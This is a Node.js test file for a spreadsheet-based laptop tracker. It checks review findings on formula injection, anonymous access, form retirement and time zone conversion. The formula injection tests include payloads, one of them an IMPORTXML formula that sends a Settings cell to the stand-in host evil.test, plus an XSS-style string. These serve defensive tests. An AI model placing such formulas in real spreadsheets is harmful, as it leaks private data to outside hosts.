'use strict';
// One test per finding from the independent review, written against the real
// property (not the implementation), plus the time zone migration.
const test = require('node:test');
const assert = require('node:assert/strict');
const { OWNER, ADMIN, D, fixture, lastRow, addForm, partsIn } = require('./fixture');

/** Like a web app request: getUi() is unavailable. */
function webApp(env) {
  env.globals.SpreadsheetApp.getUi = () => { throw new Error('Cannot call SpreadsheetApp.getUi() from this context.'); };
  return env;
}
const anon = () => webApp(fixture({ user: '' }));
function snapshot(ss) { return JSON.stringify(ss.sheets.map(s => [s.name, s.data])); }
function cellIsFormula(ss, tab, row, col) { return ss.getSheetByName(tab).isFormula(row, col); }

// ------------------------------------------------------------ 1. formula injection
test('formula injection: nothing a borrower types becomes a formula (note, name)', () => {
  const env = anon();
  const payloads = ['=JOIN(",",Settings!A2:A)', '=IMPORTXML("https://evil.test/?"&Settings!A2,"//a")', '+1+1', '-2+3', '@SUM(1)'];
  for (const p of payloads) {
    env.globals.logFromPage({ id: 'PF69N3H1', holder: 'Melissa', note: p, name: p });
    const r = env.ss.getSheetByName('Page log').getLastRow();
    assert.equal(cellIsFormula(env.ss, 'Page log', r, 5), false, 'note became a formula: ' + p);
    assert.equal(cellIsFormula(env.ss, 'Page log', r, 6), false, 'name became a formula: ' + p);
    assert.equal(lastRow(env.ss, 'Page log')[4], p, 'shown exactly as typed');
  }
});

test('formula injection: admin notes, item fields and copied form answers stay text', () => {
  const env = fixture({ user: ADMIN });
  env.globals.logMove({ id: 'PF69N3H1', holder: 'Melissa', note: '=Settings!A2' });
  assert.equal(cellIsFormula(env.ss, 'Admin log', env.ss.getSheetByName('Admin log').getLastRow(), 5), false);
  env.globals.saveItem({ isNew: true, id: '=HACK()', type: 'Laptop', model: '=A1', kit: '+1', notes: '@x' });
  const items = env.ss.getSheetByName('Items');
  const r = items.getLastRow();
  for (let c = 1; c <= 5; c++) assert.equal(items.isFormula(r, c), false, 'Items column ' + c);
  assert.equal(items.data[r - 1][0], '=HACK()');

  const env2 = fixture({ user: OWNER, scriptProps: { formId: 'F1' } });
  addForm(env2.state, 'F1');
  env2.ss.addSheet('Responses', [['T', 'Item', 'Who', 'When', 'Note'], [D('2026-12-13T10:00:00'), 'PF69N3H1', 'Melissa', '', '=Settings!A2']]);
  env2.api.retireGoogleForm_(env2.ss);
  assert.equal(cellIsFormula(env2.ss, 'Page log', 2, 5), false);
});

// ------------------------------------------------------------ 2-4. anonymous callers
test('anonymous callers: every public function is either harmless or refused', () => {
  const env = anon();
  const before = snapshot(env.ss);
  let driveTouched = 0;
  env.globals.DriveApp.getFileById = () => { driveTouched++; throw new Error('should not reach Drive'); };
  const refused = {
    setup: [], refreshStatus: [], backupNowFromMenu: [], buildLabels: [], showLinks: [], setStickerBase: [], setAdminUrl: [],
    openAdminPage: [], onOpen: [], getAdminData: [], getHistory: ['PF69N3H1'],
    logMove: [{ id: 'PF69N3H1', holder: 'Melissa' }], verifyItems: [['PF69N3H1']], saveItem: [{ id: 'X1', isNew: true }],
  };
  for (const [name, args] of Object.entries(refused)) {
    assert.throws(() => env.globals[name](...args), undefined, name + ' should refuse an anonymous caller');
  }
  env.globals.dailyBackup({ triggerUid: 'forged' });          // ignored
  env.globals.onStatusEdit({ range: { getSheet: () => ({ getName: () => 'Items' }) } });   // ignored
  assert.equal(snapshot(env.ss), before, 'no data changed');
  assert.equal(driveTouched, 0, 'no backup started');
  assert.equal(env.state.locked, false);
});

test('anonymous callers: the admin page is never served to them, and history has no emails', () => {
  const env = anon();
  assert.equal(env.api.doGet({ parameter: {} }).file, 'Borrow', 'borrower deployment without ?i');
  const ownerEnv = fixture({ user: OWNER });
  assert.equal(ownerEnv.api.doGet({ parameter: {} }).file, 'Admin');
  // a signed-in non-admin on the admin page sees history without who logged it
  const viewer = fixture({ user: 'viewer@example.com' });
  const h = viewer.globals.getHistory('7H6LX33');
  assert.ok(h.length > 0);
  assert.ok(h.every(x => x.by === ''), 'emails hidden from non-admins');
  assert.ok(fixture({ user: ADMIN }).globals.getHistory('7H6LX33').some(x => x.by === ADMIN), 'admins still see them');
});

test('backups: a borrower-page call cannot make or delete backups', () => {
  const env = anon();
  let created = 0;
  env.globals.DriveApp.getFileById = () => { created++; return {}; };
  for (let i = 0; i < 30; i++) assert.throws(() => env.globals.backupNowFromMenu());
  assert.equal(created, 0);
});

// ------------------------------------------------------------ 5, 6, 13, 18. form retirement
function withForm(opts) {
  const env = fixture({ user: OWNER, scriptProps: { formId: 'F1', itemQId: '1' } });
  const form = addForm(env.state, 'F1');
  env.ss.addSheet('Responses', [['Timestamp', 'Item', 'Who has it now?', 'When did it move?', 'Anything missing or damaged?']]
    .concat((opts && opts.rows) || [[D('2026-12-13T17:52:51'), 'PF69N3H1', 'Lee Jun Hong Eric', '', '']]));
  return { env, form };
}
const pageRows = env => env.ss.getSheetByName('Page log').data.slice(1).filter(r => r[1]);

test('retire: the form is closed before responses are copied, so a late submission cannot be lost', () => {
  const { env, form } = withForm();
  const pageLog = env.ss.getSheetByName('Page log');
  const realSet = pageLog.getRange.bind(pageLog);
  let closedAtCopy = null;
  pageLog.getRange = (...a) => { if (closedAtCopy === null && a[0] > 1) closedAtCopy = !form.accepting; return realSet(...a); };
  env.api.retireGoogleForm_(env.ss);
  assert.equal(closedAtCopy, true);
});

test('retire: a failed Responses delete is reported, and the rerun neither duplicates nor stops early', () => {
  const { env } = withForm();
  const real = env.ss.deleteSheet.bind(env.ss);
  env.ss.deleteSheet = sh => { if (sh.name === 'Responses') throw new Error('Service Spreadsheets failed'); return real(sh); };
  const first = env.api.retireGoogleForm_(env.ss);
  assert.match(first.formProblem, /could not be deleted yet/);
  assert.match(env.api.describeRetirement_(first), /could not be deleted yet/);
  assert.equal(env.scriptProps.getProperty('formId'), 'F1', 'form id kept for the retry');
  env.ss.deleteSheet = real;
  const second = env.api.retireGoogleForm_(env.ss);
  assert.equal(second.moved, 0);
  assert.equal(pageRows(env).length, 1, 'copied exactly once');
  assert.equal(env.ss.getSheetByName('Responses'), null);
  assert.equal(env.scriptProps.getProperty('formId'), null);
});

test('retire: a crash between copying and deleting (e.g. a timeout) does not duplicate on rerun', () => {
  const { env } = withForm({ rows: [[D('2026-12-13T10:00:00'), 'PF69N3H1', 'Melissa', '', ''], [D('2026-12-13T11:00:00'), '7H6LX33', 'Lvl 3 Lab', '', '']] });
  const flush = env.globals.SpreadsheetApp.flush;
  let n = 0;
  env.globals.SpreadsheetApp.flush = () => { if (n++ === 0) throw new Error('Exceeded maximum execution time'); };
  assert.throws(() => env.api.retireGoogleForm_(env.ss));
  env.globals.SpreadsheetApp.flush = flush;
  env.api.retireGoogleForm_(env.ss);
  assert.equal(pageRows(env).length, 2);
});

test('retire: a form that cannot be opened (another owner, no permission) is not marked retired', () => {
  const { env } = withForm();
  env.state.forms = {};
  env.state.formErrors = { F1: 'You do not have permission to access the requested document.' };
  env.globals.DriveApp.getFileById = () => { throw new Error('no access'); };
  const res = env.api.retireGoogleForm_(env.ss);
  assert.equal(res.formClosed, false);
  assert.match(env.api.describeRetirement_(res), /NOT retired/);
  assert.equal(env.scriptProps.getProperty('formId'), 'F1');
  assert.ok(env.ss.getSheetByName('Responses'), 'Responses kept while the form may still be live');
  assert.equal(pageRows(env).length, 1, 'responses are still copied');
  env.api.retireGoogleForm_(env.ss);
  assert.equal(pageRows(env).length, 1, 'and not copied twice on the retry');
});

test('retire: setAcceptingResponses failing is reported, not swallowed', () => {
  const { env, form } = withForm();
  form.setAcceptingResponses = () => { throw new Error('Limit exceeded'); };
  const res = env.api.retireGoogleForm_(env.ss);
  assert.equal(res.formClosed, false);
  assert.match(res.formProblem, /could not be closed/);
  assert.equal(env.scriptProps.getProperty('formId'), 'F1');
});

test('retire: with the Page log missing it stops before touching anything', () => {
  const { env, form } = withForm();
  env.ss.deleteSheet(env.ss.getSheetByName('Page log'));
  const before = snapshot(env.ss);
  assert.throws(() => env.api.retireGoogleForm_(env.ss), /Page log tab is missing/);
  assert.equal(snapshot(env.ss), before);
  assert.equal(form.accepting, true);
  assert.equal(env.scriptProps.getProperty('formId'), 'F1');
});

test('retire: rows without an item or holder are counted and reported', () => {
  const { env } = withForm({ rows: [[D('2026-12-13T10:00:00'), 'PF69N3H1', 'Melissa', '', ''], [D('2026-12-13T11:00:00'), '', 'Melissa', '', '']] });
  const res = env.api.retireGoogleForm_(env.ss);
  assert.equal(res.moved, 1);
  assert.equal(res.skipped, 1);
  assert.match(env.api.describeRetirement_(res), /1 form row\(s\) had no item or holder/);
});

test('setup(): end to end on the live tab layout, then a rerun changes nothing', () => {
  const { env, form } = withForm();
  env.ss.addSheet('Confluence import', [['No', 'Model']]);
  env.ss.addSheet('README', [['LAPTOP TRACKER: SETUP GUIDE']]);
  env.ss.addSheet('Labels', [['Serial ID', 'Model', 'Link']]);
  env.ss.tz = 'America/Los_Angeles';
  let backups = 0;
  env.globals.DriveApp = {
    getFileById: () => ({ getParents: () => ({ hasNext: () => false }) }),
    getRootFolder: () => ({ getFoldersByName: () => ({ hasNext: () => true, next: () => ({ createFile: () => { backups++; }, getFiles: () => ({ hasNext: () => false }) }) }) }),
  };
  env.globals.UrlFetchApp.fetch = () => ({ getBlob: () => ({ setName: () => ({}) }) });
  env.globals.ScriptApp.newTrigger = name => { const b = { forSpreadsheet: () => b, onEdit: () => b, timeBased: () => b, everyDays: () => b, atHour: () => b,
    create: () => { env.state.triggers.push({ getHandlerFunction: () => name, getUniqueId: () => name }); return b; } }; return b; };

  env.globals.setup();
  const names = env.ss.sheets.map(s => s.name);
  for (const gone of ['Responses', 'Confluence import', 'README']) assert.ok(!names.includes(gone), gone + ' removed');
  for (const kept of ['Status', 'Items', 'Holders', 'Page log', 'Admin log', 'Seed', 'Log', 'Settings', 'Labels']) assert.ok(names.includes(kept), kept + ' kept');
  assert.equal(form.accepting, false);
  assert.equal(form.linked, false);
  assert.equal(env.ss.getSpreadsheetTimeZone(), 'Asia/Singapore');
  assert.ok(String(env.ss.getSheetByName('Log').data[1][0]).startsWith('=ARRAYFORMULA('));
  assert.ok(!/Responses/.test(env.ss.getSheetByName('Log').data[1][0]));
  assert.equal(pageRows(env).length, 1);
  assert.equal(backups, 1, 'backup taken before changes');
  const alert = env.state.alerts.map(a => a[0]).join('\n');
  assert.match(alert, /Google Form is retired/);
  assert.match(alert, /1 form entry was copied/);
  assert.match(alert, /America\/Los_Angeles to Asia\/Singapore/);
  assert.equal(env.state.triggers.map(t => t.getHandlerFunction()).sort().join(), 'dailyBackup,onStatusEdit');

  const afterFirst = snapshot(env.ss);
  env.globals.setup();
  assert.equal(pageRows(env).length, 1, 'no duplicates on rerun');
  assert.equal(env.state.triggers.length, 2, 'no duplicate triggers');
  assert.equal(snapshot(env.ss).replace(/"Last verified[^\]]*\]/g, ''), afterFirst.replace(/"Last verified[^\]]*\]/g, ''), 'second run is a no-op');
});

// ------------------------------------------------------------ time zone
test('time zone: switching to Singapore keeps every recorded moment and every typed date', () => {
  const env = fixture({ user: OWNER });
  env.ss.tz = 'America/Los_Angeles';
  const stamp = D('2026-12-14T01:52:51Z');           // 13 Dec 17:52 in LA, 14 Dec 09:52 in Singapore
  const typedDay = env.globals.Utilities.parseDate('2026-12-10', 'America/Los_Angeles', 'yyyy-MM-dd');
  const page = env.ss.getSheetByName('Page log');
  page.data.push([stamp, 'PF69N3H1', 'Melissa', typedDay, '', '']);
  env.ss.getSheetByName('Status').data[1][8] = stamp;

  const res = env.api.fixTimeZone_(env.ss);
  assert.deepEqual({ ...res }, { from: 'America/Los_Angeles', to: 'Asia/Singapore' });
  const row = page.data[1];
  assert.equal(row[0].getTime(), stamp.getTime(), 'timestamp is the same moment');
  assert.deepEqual(partsIn(row[0], 'Asia/Singapore'), { y: 2026, mo: 12, d: 14, h: 9, mi: 52, s: 51, ms: 0 }, 'shown as Singapore time');
  assert.deepEqual(partsIn(row[3], 'Asia/Singapore'), { y: 2026, mo: 12, d: 10, h: 0, mi: 0, s: 0, ms: 0 }, '"moved on 10 Dec" is still 10 Dec');
  assert.equal(env.ss.getSheetByName('Status').data[1][8].getTime(), stamp.getTime(), 'Last verified kept');
  assert.equal(env.api.fixTimeZone_(env.ss), null, 'runs once');
});

test('time zone: without the conversion, changing the zone would have shifted times by 16 hours', () => {
  // Shows the fake models the real Sheets behaviour the conversion protects against.
  const env = fixture({ user: OWNER });
  env.ss.tz = 'America/Los_Angeles';
  const stamp = D('2026-12-14T01:52:51Z');
  env.ss.getSheetByName('Page log').data.push([stamp, 'PF69N3H1', 'Melissa', '', '', '']);
  env.ss.setSpreadsheetTimeZone('Asia/Singapore');
  const shifted = env.ss.getSheetByName('Page log').data[1][0];
  assert.equal((stamp.getTime() - shifted.getTime()) / 3600000, 16);
});

// ------------------------------------------------------------ 7. blank rows on Items
test('retiring an item leaves blank or half-typed rows on Items untouched', () => {
  const env = fixture({ user: ADMIN });
  const items = env.ss.getSheetByName('Items');
  items.data.splice(2, 0, ['', '', 'half-typed model', '', 'a note', '', '']);   // blank serial in the middle
  const st = env.ss.getSheetByName('Status').data;
  st.find(r => r[0] === 'S65VNE0R325798')[4] = 'Retired';                     // the SSD logged as Retired
  const before = items.data.map(r => r.slice());
  env.api.refreshStatus_();
  const after = items.data;
  assert.equal(after.length, before.length);
  assert.deepEqual(after[2], before[2], 'blank row untouched');
  assert.deepEqual(after.map(r => r[0]), before.map(r => r[0]), 'no row moved or duplicated');
  assert.equal(after.find(r => r[0] === 'S65VNE0R325798')[6], true, 'the retired item is ticked');
  assert.equal(after.filter(r => r[0] === 'OLD1').length, 1);
});

// ------------------------------------------------------------ 8, 9. serial matching
test('serials: a new item differing only by letter case is refused', () => {
  const env = fixture({ user: ADMIN });
  assert.throws(() => env.globals.saveItem({ isNew: true, id: 'pf69n3h1' }), /already exists as PF69N3H1/);
});

test('serials: a stored serial with odd spacing is found and logged exactly as stored', () => {
  const env = anon();
  env.ss.getSheetByName('Items').data.push(['CN-0FYY  TT', 'Laptop', 'Dell', '', '', '', false]);
  env.globals.logFromPage({ id: 'CN-0FYY  TT', holder: 'Melissa' });
  env.globals.logFromPage({ id: 'CN-0FYY TT', holder: 'Melissa' });   // a sticker typed with one space still finds it
  const rows = env.ss.getSheetByName('Page log').data.slice(1);
  assert.deepEqual(rows.map(r => r[1]), ['CN-0FYY  TT', 'CN-0FYY  TT']);
});

test('serials: Status formulas compare case-sensitively, and "Kit complete" clears only that phrase', () => {
  const { api } = fixture();
  const r = api.statusRow_(['abc1', 'Laptop', '', '', '', '', false], 2, '');
  for (const i of [4, 5, 6]) assert.match(r[i], /EXACT\(TO_TEXT\(Log!\$A\$2:\$A\), TO_TEXT\(\$A2\)\)/);
  const m = r[6].match(/REGEXMATCH\(LOWER\(n\), "([^"]+)"\)/);
  const re = new RegExp(m[1]);
  assert.ok(re.test('kit complete'));
  assert.ok(re.test('kit complete.'));
  assert.ok(re.test('kit complete, all returned'));
  assert.ok(!re.test('kit completely missing charger'));
  assert.ok(!re.test('charger missing'));
});

// ------------------------------------------------------------ 10, 11, 15. inputs
test('inputs: startHolder must be a real holder; impossible dates refused; null arguments give readable errors', () => {
  const env = fixture({ user: ADMIN });
  assert.throws(() => env.globals.saveItem({ isNew: true, id: 'NEW9', startHolder: 'Typo Persn' }), /not on the Holders tab/);
  assert.equal(env.ss.getSheetByName('Items').data.filter(r => r[0] === 'NEW9').length, 0, 'nothing half-saved');
  for (const bad of ['2026-02-31', '2026-13-01', '0001-01-01']) {
    assert.throws(() => env.globals.logMove({ id: 'PF69N3H1', holder: 'Melissa', when: bad }), /isn't a valid date/, bad);
  }
  for (const c of [() => env.globals.logMove(null), () => env.globals.saveItem(null), () => env.globals.verifyItems(null), () => env.globals.verifyItems('PF69N3H1')]) {
    try { c(); assert.fail('no error'); } catch (e) { assert.notEqual(e.name, 'TypeError', e.message); }
    assert.equal(env.state.locked, false, 'lock released');
  }
});

test('escapeHtml_ (used in the owner\'s Links dialog) escapes quotes too', () => {
  const { globals } = fixture();
  assert.equal(globals.escapeHtml_('"><img src=x onerror=1>\''), '&quot;&gt;&lt;img src=x onerror=1&gt;&#39;');
});

test('holders typed in any case are logged with one spelling, states included', () => {
  const env = fixture({ user: ADMIN });
  env.globals.logMove({ id: 'OLD1', holder: 'retired' });
  env.globals.logMove({ id: 'PF69N3H1', holder: 'melissa' });
  const log = env.ss.getSheetByName('Admin log').data.slice(-2).map(r => r[2]);
  assert.deepEqual(log, ['Retired', 'Melissa']);
  const page = anon();
  page.globals.logFromPage({ id: '7H6LX33', holder: 'out FOR repair' });
  assert.equal(lastRow(page.ss, 'Page log')[2], 'Out for repair');
});

test('retire: a form that refuses setAcceptingResponses ("Invalid data updating form") is unpublished instead', () => {
  const env = fixture({ user: OWNER, scriptProps: { formId: 'F1' } });
  const form = addForm(env.state, 'F1');
  form.published = true;
  form.setAcceptingResponses = () => { throw new Error('Invalid data updating form.'); };
  form.setCustomClosedFormMessage = () => { throw new Error('Invalid data updating form.'); };
  form.isPublished = function () { return this.published; };
  form.setPublished = function (v) { this.published = v; return this; };
  env.ss.addSheet('Responses', [['T', 'Item', 'Who', 'When', 'Note'], [D('2026-12-13T10:00:00'), 'PF69N3H1', 'Melissa', '', '']]);
  const res = env.api.retireGoogleForm_(env.ss);
  assert.equal(form.published, false);
  assert.equal(res.formClosed, true, res.formProblem);
  assert.equal(env.ss.getSheetByName('Responses'), null);
  assert.equal(pageRows(env).length, 1);
});

test('retire: if neither closing nor unpublishing works, the form stays on record', () => {
  const env = fixture({ user: OWNER, scriptProps: { formId: 'F1' } });
  const form = addForm(env.state, 'F1');
  form.setAcceptingResponses = () => { throw new Error('Invalid data updating form.'); };
  form.isPublished = () => true;
  form.setPublished = () => { throw new Error('nope'); };
  env.ss.addSheet('Responses', [['T', 'Item', 'Who', 'When', 'Note']]);
  const res = env.api.retireGoogleForm_(env.ss);
  assert.equal(res.formClosed, false);
  assert.match(res.formProblem, /Invalid data updating form/);
  assert.equal(env.scriptProps.getProperty('formId'), 'F1');
});

test('text that looks like a formula on Items stays text on Status and Labels', () => {
  const env = fixture({ user: ADMIN });
  env.globals.saveItem({ isNew: true, id: 'ZZ1', model: '-model', kit: '=1+1 test kit', notes: '@note' });
  // and a row an admin typed straight into Items (stored as text by Sheets)
  env.ss.getSheetByName('Items').data.push(['+ZZ2', 'Laptop', '=HYPERLINK("x")', '', '', '', false]);
  env.api.refreshStatus_();
  const st = env.ss.getSheetByName('Status');
  [['ZZ1', '=1+1 test kit'], ['+ZZ2', '']].forEach(([id]) => {
    const r = st.data.findIndex(x => x[0] === id) + 1;
    assert.ok(r > 0, id + ' on Status');
    for (const c of [1, 2, 3, 4]) assert.equal(st.isFormula(r, c), false, id + ' Status column ' + c);
  });
  assert.equal(st.data.find(x => x[0] === 'ZZ1')[2], '=1+1 test kit');
  const owner = fixture({ user: OWNER, docProps: { stickerBase: 'https://x.test/' } });
  owner.ss.getSheetByName('Items').data.push(['=ZZ3', 'Laptop', '=bad()', '', '', '', false]);
  owner.globals.buildLabels();
  const lab = owner.ss.getSheetByName('Labels');
  const lr = lab.data.findIndex(x => x[0] === '=ZZ3') + 1;
  assert.ok(lr > 0);
  assert.equal(lab.isFormula(lr, 1), false);
  assert.equal(lab.isFormula(lr, 2), false);
});

test('time zone write-back keeps text that looks like a formula as text', () => {
  const env = fixture({ user: OWNER });
  env.ss.tz = 'America/Los_Angeles';
  env.ss.getSheetByName('Page log').data.push([D('2026-12-14T01:52:51Z'), 'PF69N3H1', 'Melissa', '=not a date', '', '']);
  env.api.fixTimeZone_(env.ss);
  const pl = env.ss.getSheetByName('Page log');
  assert.equal(pl.isFormula(pl.data.length, 4), false);
  assert.equal(pl.data[pl.data.length - 1][3], '=not a date');
});
